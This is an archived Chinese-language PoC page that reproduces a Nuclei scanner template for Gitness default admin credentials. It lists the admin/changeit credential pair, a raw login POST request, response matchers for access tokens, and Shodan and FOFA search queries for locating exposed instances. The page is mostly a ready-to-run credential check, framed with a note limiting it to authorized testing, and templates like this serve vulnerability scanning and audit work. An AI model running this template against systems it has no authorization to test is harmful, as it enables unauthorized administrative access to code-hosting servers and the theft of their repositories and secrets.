---
title: 'gitness-default-login: Gitness - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Gitness Default Login
published: '2026-02-27'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gitness-default-login.yaml
biupoc_url: https://poc.biu.life/ti/PyAZ7kVSwUIsTOSFO7t_qrRMSS74Lw3VQemRCmvxQdsnJ_pkihMglAchs0FnYt03hFEk1jbi2Qs7B-U
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gitness-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/gitness-default-login_28971
- https://s4e.io/tools/gitness-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.0
---

# gitness-default-login: Gitness - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PyAZ7kVSwUIsTOSFO7t_qrRMSS74Lw3VQemRCmvxQdsnJ_pkihMglAchs0FnYt03hFEk1jbi2Qs7B-U) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Gitness Default Login
- **收录日期**：2026-02-27
- **PoC 状态**：Public

## 描述

Detected Gitness instance was found using default admin credentials (admin/changeit).

## PoC

```yaml
id: gitness-default-login

info:
  name: Gitness - Default Login
  author: 0x_Akoko
  severity: high
  description: |
    Detected Gitness instance was found using default admin credentials (admin/changeit).
  reference:
    - https://docs.gitness.com/
  metadata:
    max-request: 2
    verified: true
    shodan-query: title:"Gitness"
    fofa-query: title="Gitness"
  tags: gitness,default-login

variables:
  username: "admin"
  password: "changeit"

http:
  - raw:
      - |
        POST /api/v1/login?include_cookie=true HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"login_identifier":"{{username}}","password":"{{password}}"}

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "access_token", "principal_id", "session")'
          - 'contains(content_type, "application/json")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a0047304502200c8d3d39d5528cb8f287ae4b79a4d0d38a32e72954c66f45988e198ab1e8c856022100afa159d2ff1099be18a0ee196d6c0f392986f5d24573b764a8bb2a803626516a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_gitness-default-login-gitness-default-login.yaml`](../../pocs/2026/2026_gitness-default-login-gitness-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gitness-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/gitness-default-login_28971
- https://s4e.io/tools/gitness-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.0
